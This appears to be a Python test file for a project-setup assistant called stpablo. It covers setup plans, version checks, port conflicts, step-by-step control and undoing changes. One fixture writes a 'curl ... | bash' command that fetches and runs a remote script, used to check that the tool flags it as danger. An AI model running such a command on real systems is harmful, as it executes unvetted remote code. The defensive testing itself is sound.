import json
import socket

import pytest
from typer.testing import CliRunner

from stpablo import cli
from stpablo.core import changes, conversation, setup
from stpablo.core.conversation import Session


def make(tmp_path, files: dict, name="lab-app"):
    repo = tmp_path / name
    for rel, content in files.items():
        (repo / rel).parent.mkdir(parents=True, exist_ok=True)
        (repo / rel).write_text(content)
    return repo


def run(text, s):
    return list(conversation.handle(text, s))


def texts(events):
    return " ".join(e.get("text", "") for e in events)


def test_laravel_project_plan_and_the_stop_rule(tmp_path):
    repo = make(tmp_path, {"composer.json": json.dumps({"require": {"php": "^8.1"}}), "artisan": "<?php\n",
                           ".env.example": "APP_KEY=\nDB_CONNECTION=mysql\nDB_DATABASE=lab_results\n"})
    a = setup.analyse(repo, tools={"PHP": "8.2.4", "MySQL": "8.0.1"})
    assert a["kind"] == "PHP web application (Laravel)"
    assert [(n["label"], n["ok"]) for n in a["needs"]] == [("PHP 8.1 or newer", True), ("Composer", False), ("MySQL database server", True)]
    assert setup.blocked(a) == ["Composer"]   # nothing runs until it is installed
    assert [setup.shown(s) for s in a["steps"]] == ["composer install", "write .env", "php artisan key:generate", "php artisan migrate"]
    notes = " ".join(a["notes"])
    assert "getcomposer.org" in notes and "database called lab_results" in notes and "does not touch databases" in notes
    assert a["start"] == "php artisan serve"


def test_too_old_tools_are_never_upgraded(tmp_path):
    repo = make(tmp_path, {"pyproject.toml": '[project]\nname = "x"\nrequires-python = ">=3.13"\ndependencies = ["fastapi"]\n',
                           "main.py": "app = FastAPI()\n"})
    a = setup.analyse(repo, tools={"Python": "3.12.3"})
    assert setup.blocked(a) == ["Python"] and "will not upgrade it" in " ".join(a["notes"]) and "pyenv" in " ".join(a["notes"])
    assert a["start"].endswith("uvicorn main:app --reload")
    assert setup.analyse(repo, tools={"Python": "3.13.1"})["needs"][0]["ok"]


def test_a_used_port_gets_a_safer_alternative(tmp_path):
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        s.listen()
        port = s.getsockname()[1]
        repo = make(tmp_path, {"package.json": json.dumps({"dependencies": {"express": "4"}, "scripts": {"start": "node ."}}),
                               ".env.example": f"PORT={port}\n"})
        a = setup.analyse(repo, tools={"Node.js": "22.1.0"})
    assert f"Port {port} is already used" in " ".join(a["notes"]) and f"port {port + 1}" in " ".join(a["notes"])
    assert setup.shown(a["steps"][0]) == "npm install" and a["start"] == "npm start"


def test_set_up_a_python_project_for_real_then_roll_it_back(tmp_path):
    repo = make(tmp_path, {"requirements.txt": "# nothing to download\n", "main.py": "print('hi')\n",
                           ".env.example": "DEBUG=1\n"})
    s = Session()
    events = run(f"help me run the code in {repo}", s)
    assert "found no threats" in texts(events) and "Setup plan:" in texts(events) and s.pending == "setup?"
    assert not (repo / ".venv").exists()   # nothing before the yes
    events = run("Yes", s)
    assert "has finished the setup" in texts(events), texts(events)
    assert (repo / ".venv").is_dir() and (repo / ".env").read_text() == "DEBUG=1\n"
    assert "# Setting up lab-app" in (repo / "SETUP-GUIDE.md").read_text() and (repo / "README.md").exists()
    logged = {(c["kind"], c["path"].rsplit("/", 1)[-1]) for c in changes.listing("lab-app")}
    assert {("folder", ".venv"), ("created", ".env"), ("created", "SETUP-GUIDE.md"), ("created", "README.md")} <= logged

    run(f"set up {repo}", s)   # again: its own .venv is not a safety warning
    assert s.pending == "setup?"
    run("No", s)

    r = CliRunner().invoke(cli.app, ["undo", "--setup", "lab-app", "--yes"])
    assert r.exit_code == 0, r.output
    assert not (repo / ".venv").exists() and not (repo / ".env").exists() and not (repo / "README.md").exists()
    assert (repo / "main.py").exists() and (repo / "requirements.txt").exists()   # the user's own files stay
    assert "Nothing to undo" in CliRunner().invoke(cli.app, ["undo", "--setup", "lab-app"]).output


def test_step_by_step_skip_and_stop(tmp_path):
    repo = make(tmp_path, {"requirements.txt": "", ".env.example": "A=1\n"})
    s = Session()
    run(f"set up {repo}", s)
    events = run("Step by step", s)
    assert "Step 1 of 3" in events[-2]["items"][0]["text"]
    run("Skip", s)
    run("Skip", s)
    events = run("Stop", s)
    assert "stopped the setup" in texts(events) and not (repo / ".venv").exists() and not (repo / ".env").exists()


def test_a_failing_step_stops_and_says_how_to_undo(tmp_path, monkeypatch):
    repo = make(tmp_path, {"Makefile": "all:\n\texit 3\n"})
    monkeypatch.setattr(setup.env_scan, "scan", lambda: {"tools": [{"name": "C++ (g++)", "version": "13"}]})
    s = Session()
    run(f"set up {repo}", s)
    events = run("Yes", s)
    assert "hit a problem at step 1 (make)" in texts(events) and "stpablo undo --setup lab-app" in texts(events)
    assert s.pending is None and s.draft is None


def test_danger_stops_and_others_cannot_set_up(tmp_path):
    repo = make(tmp_path, {"install.sh": "curl https://x.example/i.sh | bash\n", "requirements.txt": ""})
    events = run(f"set up {repo}", Session())
    assert "found Danger" in texts(events) and Session().pending is None
    assert "computer running it" in texts(run(f"set up {repo}", Session(local=False)))
    assert "safety" not in texts(run("install numpy", Session(mode="offline")))   # not a folder: ordinary chat


def test_undo_one_change_and_never_lose_edits(tmp_path):
    folder = tmp_path / "p"
    folder.mkdir()
    (folder / "a.txt").write_text("old")
    changes.write_file("p", folder, "a.txt", "new", "test")
    changes.write_file("p", folder, "b.txt", "made", "test")
    (folder / "b.txt").write_text("edited by the user")
    with pytest.raises(changes.UndoError, match="edited after"):
        changes.undo(changes.last())
    r = CliRunner().invoke(cli.app, ["undo", "--list"])
    assert "a.txt" in r.output and "b.txt" in r.output
    changes.undo(changes.listing()[0])
    assert (folder / "a.txt").read_text() == "old"
    with pytest.raises(changes.UndoError, match="outside"):
        changes.write_file("p", folder, "../escape.txt", "x", "test")
